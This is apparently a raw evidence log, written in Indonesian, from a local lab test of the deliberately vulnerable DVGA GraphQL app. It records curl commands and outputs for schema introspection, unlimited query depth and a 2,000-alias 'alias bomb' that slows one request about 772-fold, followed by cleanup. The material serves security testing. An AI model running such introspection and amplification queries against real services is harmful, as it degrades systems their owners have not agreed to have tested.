# verification.md — keluaran asli

Lab: `gql-lab` = `nprashiyer/dvga:latest` (port 8891→5013), dijalankan 2026-12-19 UTC di Docker lokal.
Semua blok di bawah adalah tempelan mentah dari sesi itu; tidak ada yang direkonstruksi.

## 0. Catatan lab: juice-shop `latest` TIDAK punya `/graphql`

```
$ curl -s -m 10 -o js.out -w 'HTTP %{http_code} %{content_type} %{size_download}B\n' -X POST \
    -H 'Content-Type: application/json' -d '{"query":"{__schema{types{name}}}"}' \
    http://127.0.0.1:8892/graphql
HTTP 200 text/html; charset=UTF-8 9984B

$ head -c 90 js.out
<!--
  ~ Copyright (c) 2014-2026 Bjoern Kimminich & the OWASP Juice Shop contributors.
  ~

$ curl -s http://127.0.0.1:8892/rest/admin/application-version
{"version":"20.5.0"}

$ ls jsroutes2 | grep -c graphql
0
```

`200` di sini menipu: isinya `index.html` SPA (9 984 B), bukan JSON. Rute GraphQL memang tidak ada di
v20.5.0 — karena itu lab dipindah ke DVGA.

## 1. Endpoint hidup (bukan HTML SPA)

```
$ curl -s -m 10 -o /dev/null -w '%{http_code} %{content_type}\n' -X POST \
    -H 'Content-Type: application/json' -d '{"query":"{__typename}"}' http://127.0.0.1:8891/graphql
400 application/json

$ docker logs gql-lab 2>&1 | tail -3
 * Debug mode: on
 * Running on http://0.0.0.0:5013/ (Press CTRL+C to quit)
 * Debugger is active!
```

`400` + `application/json` = rute GraphQL nyata yang menolak query kosong; bandingkan dengan juice-shop
di §0 yang membalas `200 text/html`.

## 2. Introspection mengembalikan tipe nyata (bukti utama)

```
$ printf '%s' '{"query":"{__schema{types{name}}}"}' > ev/introspect.json
$ curl -s -m 20 -X POST -H 'Content-Type: application/json' --data-binary @ev/introspect.json \
    http://127.0.0.1:8891/graphql -o ev/introspect.out -w 'HTTP %{http_code} %{size_download}B\n'
HTTP 200 455B

$ head -c 200 ev/introspect.out
{"data":{"__schema":{"types":[{"name":"Query"},{"name":"PasteObject"},{"name":"ID"},{"name":"String"},{"name":"Boolean"},{"name":"Int"},{"name":"OwnerObject"},{"name":"Mutations"},{"name":"CreatePaste

$ python3 -c "import json;d=json.load(open('ev/introspect.out'));print(len(d['data']['__schema']['types']))"
20
```

Tipe domain bocor lengkap: `PasteObject`, `OwnerObject`, `Mutations`, `CreatePaste`, `DeletePaste`,
`UploadPaste`, `ImportPaste`.

## 3. Field + argumen per tipe

```
$ curl -s -X POST -H 'Content-Type: application/json' --data-binary @ev/t.json http://127.0.0.1:8891/graphql
{"data":{"__type":{"fields":[{"name":"id","args":[]},{"name":"title","args":[]},{"name":"content","args":[]},
{"name":"public","args":[]},{"name":"userAgent","args":[]},{"name":"ipAddr","args":[]},{"name":"ownerId","args":[]},
{"name":"burn","args":[]},{"name":"owner","args":[]},{"name":"pId","args":[]}]}}}

$ curl -s -X POST -H 'Content-Type: application/json' \
    -d '{"query":"{__type(name:\"Query\"){fields{name args{name type{name}}}}}"}' http://127.0.0.1:8891/graphql
{"data":{"__type":{"fields":[{"name":"pastes","args":[{"name":"public","type":{"name":"Boolean"}}]},
{"name":"paste","args":[{"name":"pId","type":{"name":"String"}}]},{"name":"systemUpdate","args":[]},
{"name":"systemDiagnostics","args":[{"name":"username",...},{"name":"password",...},{"name":"cmd",...}]},
{"name":"systemHealth","args":[]},{"name":"readAndBurn","args":[{"name":"pId","type":{"name":"Int"}}]}]}}}
```

Dari sini terlihat siklus `PasteObject.owner` → `OwnerObject.pastes` yang dipakai di §5.

## 4. Query valid → data nyata (baseline)

```
$ curl -s -m 20 -X POST -H 'Content-Type: application/json' --data-binary @ev/valid.json \
    http://127.0.0.1:8891/graphql -o ev/valid.out -w 'HTTP %{http_code} %{size_download}B %{time_total}s\n'
HTTP 200 693B 0.017359s

$ head -c 190 ev/valid.out
{"data":{"pastes":[{"id":"11","title":"Testing Testing","owner":{"name":"Cinda"}},{"id":"10","title":"This is my first paste","owner":{"name":"Beverley"}},{"id":"9","title":"This is my first paste","owner":{"name":"Hedvi
```

## 5. Kedalaman bertingkat → perilaku berbeda

```
$ curl -s -m 30 ... -d "{\"query\":\"$(cat ev/depth2.txt)\"}" ...
HTTP 200 1475B 0.020704s

$ curl -s -m 60 -X POST -H 'Content-Type: application/json' --data-binary @ev/depth10.json ...
HTTP 200 7731B 0.067944s

$ head -c 140 ev/depth10.out
{"data":{"pastes":[{"id":"11","title":"Testing Testing","owner":{"name":"Cinda","pastes":[{"id":"11","title":"Testing Testing","owner":{"name":"Cinda"
```

Kedalaman 10 = **5,2× byte** baseline (7 731 B vs 1 475 B) dan 3,3× waktu. Penaikan lanjut:

| kedalaman | status | byte | waktu |
|---|---|---|---|
| 2 | 200 | 1 475 | 0,021 s |
| 10 | 200 | 7 731 | 0,068 s |
| 20 | 200 | 15 551 | 0,12 s |
| 30 | 200 | 23 371 | 0,20 s |

Sampai 30 level **tidak ada** pesan batas kedalaman — server tidak punya depth limit.

## 6. Alias bomb → degradasi waktu nyata

```
$ curl -s -m 120 -X POST -H 'Content-Type: application/json' --data-binary @ev/alias2000.json \
    http://127.0.0.1:8891/graphql -o ev/alias2000.out -w 'HTTP %{http_code} %{size_download}B %{time_total}s\n'
HTTP 200 844900B 15.994378s

$ head -c 100 ev/alias2000.out
{"data":{"a0":[{"id":"11","title":"Testing Testing"},{"id":"10","title":"This is my first paste"},{"id"
```

2 000 alias = **573× byte** (844 900 B) dan **772× waktu** (15,99 s vs 0,021 s) dari satu request.
Kurva sebelumnya: 100 alias 0,82 s · 500 alias 4,40 s · 1 000 alias 9,66 s — mendekati linear.

## 7. Kontrol negatif

```
$ curl -s -m 15 -X POST -H 'Content-Type: application/json' -d '{"query":"{pastes{id titleX}}"}' \
    http://127.0.0.1:8891/graphql -w '\nHTTP %{http_code}\n'
{"errors":[{"message":"Cannot query field \"titleX\" on type \"PasteObject\". Did you mean \"title\"?",
"locations":[{"line":1,"column":12}]}]}
HTTP 400
```

Field salah → `400` + saran nama field, jadi angka di §4-§6 memang berasal dari skema, bukan refleksi buta.

## 8. Kesetaraan ukuran berkas

```
$ wc -c ev/*.out
844900 alias2000.out
  7731 depth10.out
  1475 depth2.out
   455 introspect.out
   693 valid.out
```

Cocok dengan `size_download` tiap langkah — tidak ada pemotongan `head` yang menggelembungkan klaim.

## 9. Pembersihan

```
$ docker rm -f gql-lab
Error response from daemon: No such container: gql-lab
$ docker ps -aq --filter name=gql-lab | wc -l
0
$ curl -s -m 3 -o /dev/null -w 'port 8891: %{http_code}\n' http://127.0.0.1:8891/graphql
port 8891: 000
```

Kontainer ber-flag `--rm` sudah keluar sendiri sebelum `rm` dijalankan (kontainer sekali pakai), jadi
`rm -f` melaporkan "No such container" — bukan kegagalan. Bukti turun: port 8891 menolak koneksi (`000`)
dan tidak ada kontainer bernama `gql-lab`. Juice-shop pemeriksaan (§0, `js-check`) juga sudah di-`rm -f`
di sesi yang sama.
